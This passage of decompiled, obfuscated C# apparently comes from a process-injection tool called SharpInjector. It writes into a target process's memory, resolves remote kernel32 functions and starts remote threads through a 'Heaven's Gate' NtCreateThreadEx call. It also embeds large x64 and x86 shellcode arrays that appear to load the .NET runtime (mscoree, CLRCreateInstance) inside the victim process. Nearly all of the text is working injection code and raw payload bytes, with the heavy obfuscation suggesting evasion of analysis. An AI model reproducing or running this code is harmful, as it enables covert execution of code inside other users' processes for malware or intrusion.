				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a == 0)
				{
					num3 = 2;
				}
				break;
			case 9:
				num13 = (uint)Marshal.SizeOf(x1A0PcBpqa7mepRkTKL(typeof(InternalStructs.THREAD_BASIC_INFORMATION).TypeHandle));
				intPtr = Marshal.AllocHGlobal((int)num13);
				num3 = 5;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ece50d7fbdd040d6a2ef88bc8e2c63c9 == 0)
				{
					num3 = 5;
				}
				break;
			case 40:
				Marshal.FreeHGlobal(intPtr4);
				num3 = 10;
				break;
			case 13:
				if (HeavensGate.operational)
				{
					num10 = MEN970BUm1h1I3f35hm("ntdll.dll");
					if (num10 != 0L)
					{
						procAddress2 = HeavensGate.GetProcAddress64(num10, "NtCreateThreadEx");
						function = XAiTRJBB8gFaW1yTXuc(num10, "NtWaitForSingleObject");
						num3 = 29;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_90878a188ca14028a4eb8ad5b1631513 != 0)
						{
							num3 = 35;
						}
						break;
					}
					goto case 19;
				}
				goto case 38;
			case 39:
				list.AddRange(BitConverter.GetBytes((ulong)(((long)text.Length + 1L) * 2)));
				num3 = 2;
				break;
			case 33:
				if (remoteProcAddress64Bit3 != 0L && remoteProcAddress64Bit4 != 0L)
				{
					num3 = 7;
					break;
				}
				goto case 41;
			case 2:
				list.AddRange(((Encoding)vfu6yYBNuuDxXQRb35G()).GetBytes(text));
				list.AddRange(new byte[2]);
				list.AddRange(BitConverter.GetBytes((ulong)(((long)P_4.Length + 1L) * 2)));
				list.AddRange(Encoding.Unicode.GetBytes(P_4));
				num3 = 4;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 == 0)
				{
					num3 = 6;
				}
				break;
			case 20:
				if (!fsLFmDUXgcPMKD2mgP7(intPtr2, IntPtr.Zero))
				{
					if (!Utils64.WriteBytesToProcess64(P_0, (ulong)(long)intPtr2, array))
					{
						num3 = 27;
						break;
					}
					if (OisOUcBLhpjRUJLGUkI())
					{
						int num9 = 29;
						num3 = num9;
						break;
					}
					goto case 13;
				}
				num3 = 18;
				break;
			case 8:
				intPtr2 = eZ256sZBphwC8Vs8tIx.AXwZdXIv9O(P_0, IntPtr.Zero, (UIntPtr)(ulong)P_1.Length, num | num2, num4);
				if (intPtr2 == IntPtr.Zero)
				{
					num3 = 2;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ccacbe0f81a74df5bf33a4f0778d6d7b == 0)
					{
						num3 = 25;
					}
					break;
				}
				if (Utils64.WriteBytesToProcess64(P_0, (ulong)(long)intPtr2, P_1))
				{
					try
					{
						ulong remoteModuleHandle64Bit = Utils64.GetRemoteModuleHandle64Bit(P_0, "kernel32.dll");
						remoteProcAddress64Bit = Utils64.GetRemoteProcAddress64Bit(P_0, remoteModuleHandle64Bit, "HeapAlloc");
						num5 = AaANcaBM7unX9HRwP8L(P_0, remoteModuleHandle64Bit, "HeapFree");
						int num6 = 2;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_250fd81766384a63b01b35dc39dcca48 == 0)
						{
							num6 = 0;
						}
						while (true)
						{
							switch (num6)
							{
							case 1:
								remoteProcAddress64Bit4 = Utils64.GetRemoteProcAddress64Bit(P_0, remoteModuleHandle64Bit, "GetProcAddress");
								num6 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d == 0)
								{
									num6 = 0;
								}
								continue;
							case 2:
								remoteProcAddress64Bit2 = Utils64.GetRemoteProcAddress64Bit(P_0, remoteModuleHandle64Bit, "GetProcessHeap");
								remoteProcAddress64Bit3 = Utils64.GetRemoteProcAddress64Bit(P_0, remoteModuleHandle64Bit, "LoadLibraryA");
								num6 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_48b49a19c588467ea8af58d6e35e3a2e != 0)
								{
									num6 = 1;
								}
								continue;
							case 0:
								break;
							}
							break;
						}
					}
					catch
					{
						InjectionStatusCode injectionStatusCode = InjectionStatusCode.COULDNT_GET_REMOTE_PROCEDURE_HANDLE;
						int num7 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 == 0)
						{
							num7 = 0;
						}
						return num7 switch
						{
							_ => injectionStatusCode, 
						};
					}
					goto case 37;
				}
				num3 = 32;
				break;
			case 27:
				return InjectionStatusCode.COULDNT_WRITE_TO_PROCESS;
			case 3:
				return InjectionStatusCode.COULDNT_GET_EXITCODE;
			case 23:
			{
				InternalStructs.THREAD_BASIC_INFORMATION? tHREAD_BASIC_INFORMATION = Marshal.PtrToStructure<InternalStructs.THREAD_BASIC_INFORMATION>(intPtr);
				tPXLufB8h36VyJ5f5G0(intPtr);
				exitStatus = tHREAD_BASIC_INFORMATION.ExitStatus;
				goto IL_0550;
			}
			case 14:
				{
					return InjectionStatusCode.EXCEEDED_TIMEOUT;
				}
				IL_0550:
				if (exitStatus != uint.MaxValue)
				{
					return InjectionStatusCode.SUCCESS;
				}
				num3 = 11;
				break;
			}
		}
	}

	static SharpInjector()
	{
		int num = 1;
		int num2 = num;
		while (true)
		{
			switch (num2)
			{
			case 1:
				jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d82f76cc7f65446ba4ea176f812ac2c5 == 0)
				{
					num2 = 0;
				}
				break;
			case 2:
				vWwZR0fQBx = new byte[2882]
				{
					85, 72, 137, 229, 72, 131, 236, 64, 73, 137,
					204, 65, 255, 84, 36, 16, 72, 137, 193, 186,
					8, 0, 0, 0, 65, 184, 0, 4, 0, 0,
					65, 255, 20, 36, 72, 137, 195, 73, 139, 4,
					36, 72, 137, 131, 144, 1, 0, 0, 73, 139,
					68, 36, 8, 72, 137, 131, 152, 1, 0, 0,
					73, 139, 68, 36, 16, 72, 137, 131, 160, 1,
					0, 0, 73, 139, 68, 36, 24, 72, 137, 131,
					168, 1, 0, 0, 73, 139, 68, 36, 32, 72,
					137, 131, 176, 1, 0, 0, 73, 139, 68, 36,
					40, 72, 137, 131, 208, 0, 0, 0, 73, 139,
					68, 36, 48, 72, 137, 131, 216, 0, 0, 0,
					76, 137, 224, 72, 131, 192, 64, 72, 137, 131,
					88, 2, 0, 0, 76, 137, 224, 72, 131, 192,
					64, 73, 3, 68, 36, 56, 72, 131, 192, 8,
					72, 137, 131, 96, 2, 0, 0, 232, 139, 6,
					0, 0, 72, 131, 248, 0, 15, 132, 236, 3,
					0, 0, 72, 137, 91, 8, 232, 65, 4, 0,
					0, 72, 137, 67, 16, 232, 129, 4, 0, 0,
					72, 137, 67, 24, 72, 139, 75, 16, 72, 139,
					83, 24, 76, 139, 67, 8, 255, 147, 248, 1,
					0, 0, 72, 131, 248, 0, 15, 133, 186, 3,
					0, 0, 72, 139, 3, 72, 139, 0, 72, 139,
					64, 40, 72, 137, 67, 32, 72, 137, 216, 72,
					131, 192, 40, 72, 137, 67, 48, 72, 139, 11,
					72, 139, 83, 48, 255, 83, 32, 72, 131, 248,
					0, 15, 133, 141, 3, 0, 0, 232, 120, 4,
					0, 0, 72, 137, 67, 56, 72, 137, 216, 72,
					131, 192, 64, 72, 137, 67, 72, 72, 137, 216,
					72, 131, 192, 80, 72, 137, 67, 88, 72, 139,
					67, 40, 72, 139, 0, 72, 139, 64, 24, 72,
					137, 67, 96, 72, 139, 75, 40, 72, 199, 194,
					1, 0, 0, 0, 76, 139, 67, 88, 73, 199,
					193, 0, 0, 0, 0, 255, 83, 96, 72, 131,
					248, 0, 117, 26, 72, 139, 67, 80, 72, 139,
					0, 72, 139, 0, 72, 139, 75, 80, 72, 139,
					83, 56, 76, 139, 67, 72, 255, 208, 235, 199,
					72, 131, 123, 64, 0, 15, 132, 27, 3, 0,
					0, 72, 139, 67, 64, 72, 139, 0, 72, 139,
					64, 72, 72, 137, 67, 104, 232, 64, 4, 0,
					0, 72, 137, 67, 112, 232, 128, 4, 0, 0,
					72, 137, 67, 120, 72, 137, 216, 72, 5, 128,
					0, 0, 0, 72, 137, 131, 136, 0, 0, 0,
					72, 139, 75, 64, 72, 139, 83, 120, 76, 139,
					67, 112, 76, 139, 139, 136, 0, 0, 0, 255,
					83, 104, 72, 131, 248, 0, 15, 133, 202, 2,
					0, 0, 72, 131, 187, 128, 0, 0, 0, 0,
					15, 132, 188, 2, 0, 0, 72, 139, 131, 128,
					0, 0, 0, 72, 139, 0, 72, 139, 64, 80,
					72, 137, 131, 144, 0, 0, 0, 72, 139, 139,
					128, 0, 0, 0, 255, 147, 144, 0, 0, 0,
					72, 131, 248, 0, 15, 133, 144, 2, 0, 0,
					72, 139, 131, 128, 0, 0, 0, 72, 139, 0,
					72, 139, 64, 104, 72, 137, 131, 152, 0, 0,
					0, 72, 137, 216, 72, 5, 160, 0, 0, 0,
					72, 137, 131, 168, 0, 0, 0, 232, 49, 4,
					0, 0, 72, 137, 131, 176, 0, 0, 0, 72,
					139, 139, 128, 0, 0, 0, 72, 139, 147, 168,
					0, 0, 0, 255, 147, 152, 0, 0, 0, 72,
					131, 187, 160, 0, 0, 0, 0, 15, 132, 61,
					2, 0, 0, 72, 137, 216, 72, 5, 184, 0,
					0, 0, 72, 137, 131, 192, 0, 0, 0, 72,
					139, 131, 160, 0, 0, 0, 72, 139, 0, 72,
					139, 0, 72, 137, 131, 200, 0, 0, 0, 72,
					139, 139, 160, 0, 0, 0, 72, 139, 147, 176,
					0, 0, 0, 76, 139, 131, 192, 0, 0, 0,
					255, 147, 200, 0, 0, 0, 72, 131, 187, 184,
					0, 0, 0, 0, 15, 132, 240, 1, 0, 0,
					185, 8, 0, 0, 0, 232, 242, 1, 0, 0,
					72, 137, 131, 224, 0, 0, 0, 72, 139, 147,
					216, 0, 0, 0, 137, 16, 199, 64, 4, 0,
					0, 0, 0, 185, 17, 0, 0, 0, 186, 1,
					0, 0, 0, 76, 139, 131, 224, 0, 0, 0,
					255, 147, 200, 1, 0, 0, 72, 137, 131, 232,
					0, 0, 0, 72, 139, 139, 232, 0, 0, 0,
					255, 147, 208, 1, 0, 0, 72, 139, 131, 232,
					0, 0, 0, 72, 139, 72, 16, 72, 139, 147,
					208, 0, 0, 0, 76, 139, 131, 216, 0, 0,
					0, 232, 154, 3, 0, 0, 72, 139, 139, 232,
					0, 0, 0, 255, 147, 216, 1, 0, 0, 72,
					137, 216, 72, 5, 240, 0, 0, 0, 72, 137,
					131, 248, 0, 0, 0, 72, 139, 131, 184, 0,
					0, 0, 72, 139, 0, 72, 139, 128, 104, 1,
					0, 0, 72, 137, 131, 0, 1, 0, 0, 72,
					139, 139, 184, 0, 0, 0, 72, 139, 147, 232,
					0, 0, 0, 76, 139, 131, 248, 0, 0, 0,
					255, 147, 0, 1, 0, 0, 72, 131, 248, 0,
					72, 131, 187, 240, 0, 0, 0, 0, 15, 132,
					36, 1, 0, 0, 72, 137, 216, 72, 5, 8,
					1, 0, 0, 72, 137, 131, 16, 1, 0, 0,
					232, 101, 3, 0, 0, 72, 137, 131, 24, 1,
					0, 0, 72, 139, 131, 240, 0, 0, 0, 72,
					139, 0, 72, 139, 128, 136, 0, 0, 0, 72,
					137, 131, 32, 1, 0, 0, 72, 139, 139, 240,
					0, 0, 0, 72, 139, 147, 24, 1, 0, 0,
					76, 139, 131, 16, 1, 0, 0, 255, 147, 32,
					1, 0, 0, 72, 131, 248, 0, 15, 133, 203,
					0, 0, 0, 72, 131, 187, 8, 1, 0, 0,
					0, 15, 132, 189, 0, 0, 0, 185, 12, 0,
					0, 0, 186, 0, 0, 0, 0, 65, 184, 0,
					0, 0, 0, 255, 147, 232, 1, 0, 0, 72,
					137, 131, 40, 1, 0, 0, 232, 14, 3, 0,
					0, 72, 137, 131, 48, 1, 0, 0, 232, 2,
					3, 0, 0, 72, 137, 131, 56, 1, 0, 0,
					72, 139, 131, 8, 1, 0, 0, 72, 139, 0,
					72, 139, 128, 200, 1, 0, 0, 72, 137, 131,
					64, 1, 0, 0, 232, 164, 2, 0, 0, 72,
					137, 131, 72, 1, 0, 0, 72, 139, 139, 8,
					1, 0, 0, 72, 139, 147, 72, 1, 0, 0,
					65, 184, 24, 1, 0, 0, 65, 185, 0, 0,
					0, 0, 72, 139, 131, 48, 1, 0, 0, 72,
					137, 68, 36, 32, 72, 139, 131, 40, 1, 0,
					0, 72, 137, 68, 36, 40, 72, 139, 179, 56,
					1, 0, 0, 72, 139, 6, 72, 137, 68, 36,
					48, 72, 139, 70, 8, 72, 137, 68, 36, 56,
					72, 139, 70, 16, 72, 137, 68, 36, 62, 255,
					147, 64, 1, 0, 0, 72, 131, 248, 0, 117,
					5, 72, 137, 236, 93, 195, 72, 199, 192, 255,
					255, 255, 255, 72, 137, 236, 93, 195, 85, 72,
					137, 229, 72, 131, 236, 32, 72, 137, 77, 248,
					255, 147, 160, 1, 0, 0, 72, 137, 193, 186,
					8, 0, 0, 0, 76, 139, 69, 248, 255, 147,
					144, 1, 0, 0, 72, 137, 236, 93, 195, 85,
					72, 137, 229, 72, 131, 236, 32, 72, 137, 77,
					248, 255, 147, 160, 1, 0, 0, 72, 137, 193,
					186, 0, 0, 0, 0, 76, 139, 69, 248, 255,
					147, 152, 1, 0, 0, 72, 137, 236, 93, 195,
					85, 72, 137, 229, 72, 131, 236, 32, 185, 16,
					0, 0, 0, 232, 156, 255, 255, 255, 199, 0,
					141, 24, 128, 146, 102, 199, 64, 4, 142, 14,
					102, 199, 64, 6, 103, 72, 198, 64, 8, 179,
					198, 64, 9, 12, 198, 64, 10, 127, 198, 64,
					11, 168, 198, 64, 12, 56, 198, 64, 13, 132,
					198, 64, 14, 232, 198, 64, 15, 222, 72, 137,
					236, 93, 195, 85, 72, 137, 229, 72, 131, 236,
					32, 185, 16, 0, 0, 0, 232, 83, 255, 255,
					255, 199, 0, 158, 219, 50, 211, 102, 199, 64,
					4, 179, 185, 102, 199, 64, 6, 37, 65, 198,
					64, 8, 130, 198, 64, 9, 7, 198, 64, 10,
					161, 198, 64, 11, 72, 198, 64, 12, 132, 198,
					64, 13, 245, 198, 64, 14, 50, 198, 64, 15,
					22, 72, 137, 236, 93, 195, 85, 72, 137, 229,
					72, 131, 236, 32, 185, 16, 0, 0, 0, 232,
					10, 255, 255, 255, 199, 0, 210, 209, 57, 189,
					102, 199, 64, 4, 47, 186, 102, 199, 64, 6,
					106, 72, 198, 64, 8, 137, 198, 64, 9, 176,
					198, 64, 10, 180, 198, 64, 11, 176, 198, 64,
					12, 203, 198, 64, 13, 70, 198, 64, 14, 104,
					198, 64, 15, 145, 72, 137, 236, 93, 195, 85,
					72, 137, 229, 72, 131, 236, 32, 185, 16, 0,
					0, 0, 232, 193, 254, 255, 255, 199, 0, 34,
					103, 47, 203, 102, 199, 64, 4, 58, 171, 102,
					199, 64, 6, 210, 17, 198, 64, 8, 156, 198,
					64, 9, 64, 198, 64, 10, 0, 198, 64, 11,
					192, 198, 64, 12, 79, 198, 64, 13, 163, 198,
					64, 14, 10, 198, 64, 15, 62, 72, 137, 236,
					93, 195, 85, 72, 137, 229, 72, 131, 236, 32,
					185, 16, 0, 0, 0, 232, 120, 254, 255, 255,
					199, 0, 35, 103, 47, 203, 102, 199, 64, 4,
					58, 171, 102, 199, 64, 6, 210, 17, 198, 64,
					8, 156, 198, 64, 9, 64, 198, 64, 10, 0,
					198, 64, 11, 192, 198, 64, 12, 79, 198, 64,
					13, 163, 198, 64, 14, 10, 198, 64, 15, 62,
					72, 137, 236, 93, 195, 85, 72, 137, 229, 72,
					131, 236, 32, 185, 16, 0, 0, 0, 232, 47,
					254, 255, 255, 199, 0, 220, 150, 246, 5, 102,
					199, 64, 4, 41, 43, 102, 199, 64, 6, 99,
					54, 198, 64, 8, 173, 198, 64, 9, 139, 198,
					64, 10, 196, 198, 64, 11, 56, 198, 64, 12,
					156, 198, 64, 13, 242, 198, 64, 14, 167, 198,
					64, 15, 19, 72, 137, 236, 93, 195, 85, 72,
					137, 229, 72, 131, 236, 32, 138, 2, 136, 1,
					72, 255, 194, 72, 255, 193, 73, 255, 200, 73,
					131, 248, 0, 117, 237, 184, 1, 0, 0, 0,
					72, 137, 236, 93, 195, 85, 72, 137, 229, 72,
					131, 236, 32, 72, 139, 131, 96, 2, 0, 0,
					72, 137, 193, 255, 147, 224, 1, 0, 0, 72,
					137, 236, 93, 195, 85, 72, 137, 229, 72, 131,
					236, 32, 72, 139, 131, 88, 2, 0, 0, 72,
					137, 193, 255, 147, 224, 1, 0, 0, 72, 137,
					236, 93, 195, 85, 72, 137, 229, 72, 131, 236,
					32, 185, 24, 0, 0, 0, 232, 135, 253, 255,
					255, 80, 72, 137, 193, 255, 147, 240, 1, 0,
					0, 88, 72, 137, 236, 93, 195, 85, 72, 137,
					229, 72, 131, 236, 40, 65, 84, 185, 12, 0,
					0, 0, 232, 99, 253, 255, 255, 198, 0, 109,
					198, 64, 1, 115, 198, 64, 2, 99, 198, 64,
					3, 111, 198, 64, 4, 114, 198, 64, 5, 101,
					198, 64, 6, 101, 198, 64, 7, 46, 198, 64,
					8, 100, 198, 64, 9, 108, 198, 64, 10, 108,
					198, 64, 11, 0, 73, 137, 196, 72, 137, 193,
					255, 147, 168, 1, 0, 0, 72, 131, 248, 0,
					15, 132, 176, 3, 0, 0, 72, 137, 131, 184,
					1, 0, 0, 76, 137, 225, 232, 56, 253, 255,
					255, 185, 13, 0, 0, 0, 232, 5, 253, 255,
					255, 198, 0, 111, 198, 64, 1, 108, 198, 64,
					2, 101, 198, 64, 3, 97, 198, 64, 4, 117,
					198, 64, 5, 116, 198, 64, 6, 51, 198, 64,
					7, 50, 198, 64, 8, 46, 198, 64, 9, 100,
					198, 64, 10, 108, 198, 64, 11, 108, 198, 64,
					12, 0, 73, 137, 196, 72, 137, 193, 255, 147,
					168, 1, 0, 0, 72, 131, 248, 0, 15, 132,
					78, 3, 0, 0, 72, 137, 131, 192, 1, 0,
					0, 76, 137, 225, 232, 214, 252, 255, 255, 185,
					16, 0, 0, 0, 232, 163, 252, 255, 255, 198,
					0, 83, 198, 64, 1, 97, 198, 64, 2, 102,
					198, 64, 3, 101, 198, 64, 4, 65, 198, 64,
					5, 114, 198, 64, 6, 114, 198, 64, 7, 97,
					198, 64, 8, 121, 198, 64, 9, 67, 198, 64,
					10, 114, 198, 64, 11, 101, 198, 64, 12, 97,
					198, 64, 13, 116, 198, 64, 14, 101, 198, 64,
					15, 0, 73, 137, 196, 72, 139, 139, 192, 1,
					0, 0, 72, 137, 194, 255, 147, 176, 1, 0,
					0, 72, 131, 248, 0, 15, 132, 217, 2, 0,
					0, 72, 137, 131, 200, 1, 0, 0, 76, 137,
					225, 232, 97, 252, 255, 255, 185, 14, 0, 0,
					0, 232, 46, 252, 255, 255, 198, 0, 83, 198,
					64, 1, 97, 198, 64, 2, 102, 198, 64, 3,
					101, 198, 64, 4, 65, 198, 64, 5, 114, 198,
					64, 6, 114, 198, 64, 7, 97, 198, 64, 8,
					121, 198, 64, 9, 76, 198, 64, 10, 111, 198,
					64, 11, 99, 198, 64, 12, 107, 198, 64, 13,
					0, 73, 137, 196, 72, 139, 139, 192, 1, 0,
					0, 72, 137, 194, 255, 147, 176, 1, 0, 0,
					72, 131, 248, 0, 15, 132, 108, 2, 0, 0,
					72, 137, 131, 208, 1, 0, 0, 76, 137, 225,
					232, 244, 251, 255, 255, 185, 16, 0, 0, 0,
					232, 193, 251, 255, 255, 198, 0, 83, 198, 64,
					1, 97, 198, 64, 2, 102, 198, 64, 3, 101,
					198, 64, 4, 65, 198, 64, 5, 114, 198, 64,
					6, 114, 198, 64, 7, 97, 198, 64, 8, 121,
					198, 64, 9, 85, 198, 64, 10, 110, 198, 64,
					11, 108, 198, 64, 12, 111, 198, 64, 13, 99,
					198, 64, 14, 107, 198, 64, 15, 0, 73, 137,
					196, 72, 139, 139, 192, 1, 0, 0, 72, 137,
					194, 255, 147, 176, 1, 0, 0, 72, 131, 248,
					0, 15, 132, 247, 1, 0, 0, 72, 137, 131,
					216, 1, 0, 0, 76, 137, 225, 232, 127, 251,
					255, 255, 185, 15, 0, 0, 0, 232, 76, 251,
					255, 255, 198, 0, 83, 198, 64, 1, 121, 198,
					64, 2, 115, 198, 64, 3, 65, 198, 64, 4,
					108, 198, 64, 5, 108, 198, 64, 6, 111, 198,
					64, 7, 99, 198, 64, 8, 83, 198, 64, 9,
					116, 198, 64, 10, 114, 198, 64, 11, 105, 198,
					64, 12, 110, 198, 64, 13, 103, 198, 64, 14,
					0, 73, 137, 196, 72, 139, 139, 192, 1, 0,
					0, 72, 137, 194, 255, 147, 176, 1, 0, 0,
					72, 131, 248, 0, 15, 132, 134, 1, 0, 0,
					72, 137, 131, 224, 1, 0, 0, 76, 137, 225,
					232, 14, 251, 255, 255, 185, 22, 0, 0, 0,
					232, 219, 250, 255, 255, 198, 0, 83, 198, 64,
					1, 97, 198, 64, 2, 102, 198, 64, 3, 101,
					198, 64, 4, 65, 198, 64, 5, 114, 198, 64,
					6, 114, 198, 64, 7, 97, 198, 64, 8, 121,
					198, 64, 9, 67, 198, 64, 10, 114, 198, 64,
					11, 101, 198, 64, 12, 97, 198, 64, 13, 116,
					198, 64, 14, 101, 198, 64, 15, 86, 198, 64,
					16, 101, 198, 64, 17, 99, 198, 64, 18, 116,
					198, 64, 19, 111, 198, 64, 20, 114, 198, 64,
					21, 0, 73, 137, 196, 72, 139, 139, 192, 1,
					0, 0, 72, 137, 194, 255, 147, 176, 1, 0,
					0, 72, 131, 248, 0, 15, 132, 249, 0, 0,
					0, 72, 137, 131, 232, 1, 0, 0, 76, 137,
					225, 232, 129, 250, 255, 255, 185, 12, 0, 0,
					0, 232, 78, 250, 255, 255, 198, 0, 86, 198,
					64, 1, 97, 198, 64, 2, 114, 198, 64, 3,
					105, 198, 64, 4, 97, 198, 64, 5, 110, 198,
					64, 6, 116, 198, 64, 7, 73, 198, 64, 8,
					110, 198, 64, 9, 105, 198, 64, 10, 116, 198,
					64, 11, 0, 73, 137, 196, 72, 139, 139, 192,
					1, 0, 0, 72, 137, 194, 255, 147, 176, 1,
					0, 0, 72, 131, 248, 0, 15, 132, 148, 0,
					0, 0, 72, 137, 131, 240, 1, 0, 0, 76,
					137, 225, 232, 28, 250, 255, 255, 185, 18, 0,
					0, 0, 232, 233, 249, 255, 255, 198, 0, 67,
					198, 64, 1, 76, 198, 64, 2, 82, 198, 64,
					3, 67, 198, 64, 4, 114, 198, 64, 5, 101,
					198, 64, 6, 97, 198, 64, 7, 116, 198, 64,
					8, 101, 198, 64, 9, 73, 198, 64, 10, 110,
					198, 64, 11, 115, 198, 64, 12, 116, 198, 64,
					13, 97, 198, 64, 14, 110, 198, 64, 15, 99,
					198, 64, 16, 101, 198, 64, 17, 0, 73, 137,
					196, 72, 139, 139, 184, 1, 0, 0, 72, 137,
					194, 255, 147, 176, 1, 0, 0, 72, 131, 248,
					0, 116, 27, 72, 137, 131, 248, 1, 0, 0,
					76, 137, 225, 232, 163, 249, 255, 255, 184, 1,
					0, 0, 0, 65, 92, 72, 137, 236, 93, 195,
					184, 0, 0, 0, 0, 65, 92, 72, 137, 236,
					93, 195
				};
				nSwZXHdJsf = new byte[2221]
				{
					139, 68, 36, 4, 137, 198, 255, 86, 8, 104,
					0, 4, 0, 0, 106, 8, 80, 255, 22, 137,
					195, 139, 6, 137, 131, 44, 1, 0, 0, 139,
					70, 4, 137, 131, 48, 1, 0, 0, 139, 70,
					8, 137, 131, 52, 1, 0, 0, 139, 70, 12,
					137, 131, 56, 1, 0, 0, 139, 70, 16, 137,
					131, 60, 1, 0, 0, 139, 70, 20, 137, 131,
					144, 1, 0, 0, 139, 70, 24, 137, 131, 148,
					1, 0, 0, 137, 240, 131, 192, 32, 137, 131,
					200, 0, 0, 0, 137, 240, 131, 192, 32, 3,
					70, 28, 131, 192, 4, 137, 131, 204, 0, 0,
					0, 232, 210, 2, 0, 0, 131, 248, 0, 15,
					132, 193, 2, 0, 0, 137, 91, 4, 232, 161,
					6, 0, 0, 137, 67, 8, 232, 211, 6, 0,
					0, 137, 67, 12, 255, 115, 4, 255, 115, 12,
					255, 115, 8, 255, 147, 96, 1, 0, 0, 131,
					248, 0, 15, 133, 150, 2, 0, 0, 139, 3,
					139, 0, 139, 64, 20, 137, 67, 14, 137, 216,
					131, 192, 18, 137, 67, 22, 255, 115, 22, 255,
					51, 255, 83, 14, 131, 248, 0, 15, 133, 115,
					2, 0, 0, 232, 202, 6, 0, 0, 137, 67,
					26, 137, 216, 131, 192, 30, 137, 67, 34, 137,
					216, 131, 192, 38, 137, 67, 42, 139, 67, 18,
					139, 0, 139, 64, 12, 137, 67, 46, 106, 0,
					255, 115, 42, 106, 1, 255, 115, 18, 255, 83,
					46, 131, 248, 0, 117, 20, 139, 67, 38, 139,
					0, 139, 0, 255, 115, 34, 255, 115, 26, 255,
					115, 38, 255, 208, 235, 218, 131, 123, 30, 0,
					15, 132, 32, 2, 0, 0, 139, 67, 30, 139,
					0, 139, 64, 36, 137, 67, 50, 232, 166, 6,
					0, 0, 137, 67, 54, 232, 216, 6, 0, 0,
					137, 67, 58, 137, 216, 131, 192, 62, 137, 67,
					66, 255, 115, 66, 255, 115, 54, 255, 115, 58,
					255, 115, 30, 255, 83, 50, 131, 248, 0, 15,
					133, 229, 1, 0, 0, 131, 123, 62, 0, 15,
					132, 219, 1, 0, 0, 139, 67, 62, 139, 0,
					139, 64, 40, 137, 67, 70, 255, 115, 62, 255,
					83, 70, 131, 248, 0, 15, 133, 193, 1, 0,
					0, 139, 67, 62, 139, 0, 139, 64, 52, 137,
					67, 74, 137, 216, 131, 192, 78, 137, 67, 82,
					232, 179, 6, 0, 0, 137, 67, 86, 255, 115,
					82, 255, 115, 62, 255, 83, 74, 131, 123, 78,
					0, 15, 132, 147, 1, 0, 0, 137, 216, 131,
					192, 90, 137, 67, 94, 139, 67, 78, 139, 0,
					139, 0, 137, 67, 98, 255, 115, 94, 255, 115,
					86, 255, 115, 78, 255, 83, 98, 131, 123, 90,
					0, 15, 132, 107, 1, 0, 0, 139, 131, 144,
					1, 0, 0, 137, 67, 102, 139, 131, 148, 1,
					0, 0, 137, 67, 106, 106, 8, 232, 4, 5,
					0, 0, 137, 67, 110, 139, 67, 110, 139, 123,
					106, 137, 56, 199, 64, 4, 0, 0, 0, 0,
					255, 115, 110, 106, 1, 106, 17, 255, 147, 72,
					1, 0, 0, 137, 67, 114, 255, 115, 114, 255,
					147, 76, 1, 0, 0, 139, 67, 114, 131, 192,
					12, 255, 48, 255, 115, 102, 255, 115, 106, 232,
					168, 4, 0, 0, 255, 115, 114, 255, 147, 80,
					1, 0, 0, 137, 216, 131, 192, 118, 137, 67,
					122, 139, 67, 90, 139, 0, 139, 128, 180, 0,
					0, 0, 137, 67, 126, 255, 115, 122, 255, 115,
					114, 255, 115, 90, 255, 83, 126, 131, 248, 0,
					15, 133, 224, 0, 0, 0, 131, 123, 118, 0,
					15, 132, 214, 0, 0, 0, 137, 216, 5, 130,
					0, 0, 0, 137, 131, 134, 0, 0, 0, 232,
					8, 6, 0, 0, 137, 131, 138, 0, 0, 0,
					139, 67, 118, 139, 0, 139, 64, 68, 137, 131,
					142, 0, 0, 0, 255, 179, 134, 0, 0, 0,
					255, 179, 138, 0, 0, 0, 255, 115, 118, 255,
					147, 142, 0, 0, 0, 131, 248, 0, 15, 133,
					146, 0, 0, 0, 131, 187, 130, 0, 0, 0,
					0, 15, 132, 133, 0, 0, 0, 106, 0, 106,
					0, 106, 12, 255, 147, 88, 1, 0, 0, 137,
					131, 146, 0, 0, 0, 232, 206, 5, 0, 0,
					137, 131, 150, 0, 0, 0, 232, 195, 5, 0,
					0, 137, 131, 154, 0, 0, 0, 139, 131, 130,
					0, 0, 0, 139, 0, 139, 128, 228, 0, 0,
					0, 137, 131, 158, 0, 0, 0, 232, 150, 5,
					0, 0, 137, 131, 162, 0, 0, 0, 255, 179,
					150, 0, 0, 0, 255, 179, 146, 0, 0, 0,
					139, 131, 154, 0, 0, 0, 255, 112, 12, 255,
					112, 8, 255, 112, 4, 255, 48, 106, 0, 104,
					24, 1, 0, 0, 255, 179, 162, 0, 0, 0,
					255, 179, 130, 0, 0, 0, 255, 147, 158, 0,
					0, 0, 131, 248, 0, 117, 3, 194, 4, 0,
					184, 255, 255, 255, 255, 194, 4, 0, 106, 12,
					232, 163, 3, 0, 0, 198, 0, 109, 198, 64,
					1, 115, 198, 64, 2, 99, 198, 64, 3, 111,
					198, 64, 4, 114, 198, 64, 5, 101, 198, 64,
					6, 101, 198, 64, 7, 46, 198, 64, 8, 100,
